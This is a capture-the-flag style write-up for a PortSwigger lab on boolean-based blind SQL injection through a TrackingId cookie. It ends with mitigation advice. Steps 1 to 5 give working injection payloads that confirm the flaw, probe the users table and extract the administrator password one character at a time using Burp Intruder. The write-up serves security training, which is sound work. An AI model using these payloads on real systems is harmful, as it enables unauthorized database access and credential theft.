# Blind SQL Injection with Conditional Responses

**Lab:** [PortSwigger — Blind SQL injection with conditional responses](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses)
**Difficulty:** Practitioner
**Category:** SQL Injection — Blind (Boolean-based)

## Vulnerability

The application is vulnerable to SQL injection through the `TrackingId` cookie, but the HTTP response never shows query results or database errors directly. Instead, the page displays a "Welcome back" message only when the underlying query's `WHERE` condition evaluates to true. This is **blind SQL injection**: the attacker has to infer the result of an injected condition from the application's *behavior*, not from visible output. A standard UNION attack does not work here, because there is no column in the response to carry extracted data back out.

## Goal

Determine the administrator's password one character at a time, using only the presence or absence of the "Welcome back" message as a signal.

## Steps

**1. Confirm the parameter is injectable.**

```
Cookie: TrackingId=xyz' AND '1'='1
→ "Welcome back" displayed (condition is true)

Cookie: TrackingId=xyz' AND '1'='2
→ No "Welcome back" message (condition is false)
```

The page's behavior changes based on a condition I control, confirming the injection point.

**2. Confirm a `users` table exists.**

```sql
xyz' AND (SELECT 'x' FROM users LIMIT 1)='x
```

"Welcome back" is displayed, confirming the `users` table exists.

**3. Confirm the `administrator` username exists.**

```sql
xyz' AND (SELECT username FROM users WHERE username='administrator')='administrator
```

Condition is true → the `administrator` account exists.

**4. Determine the password length.**

```sql
xyz' AND (SELECT username FROM users WHERE username='administrator' AND LENGTH(password)>8)='administrator
```

I automated this with Burp Suite **Intruder**, iterating the length value until the condition flipped from true to false, pinpointing the exact length (20 characters).

**5. Recover the password character by character.**

```sql
xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')>'m
```

For each position, binary search narrows down the character: if the condition is true, the character is greater than `m` in ASCII order, so the search range shifts upward; if false, it shifts downward. Intruder's cluster-bomb/character-range payloads automated this across all 20 positions.

## Result

Reconstructed the administrator's full password character-by-character and used it to log in.

## Key takeaway

Blind SQLi doesn't require the database to leak data directly — a single true/false signal (a message appearing or not) is enough to extract arbitrary data, given enough requests. Using `>` comparisons with a binary search cuts the number of requests needed from ~hundreds (linear, one character guess at a time) down to a handful per character (binary search over the ASCII range), which is why tools like Burp Intruder are used to automate it rather than testing manually.

## Mitigation

- Use parameterized queries so injected conditions are never evaluated as SQL.
- Avoid exposing any behavioral difference (timing, message content, status code) that depends on query results.
- Rate-limit or detect abnormal volumes of near-identical requests, which is a strong signal of an automated blind-injection attack.
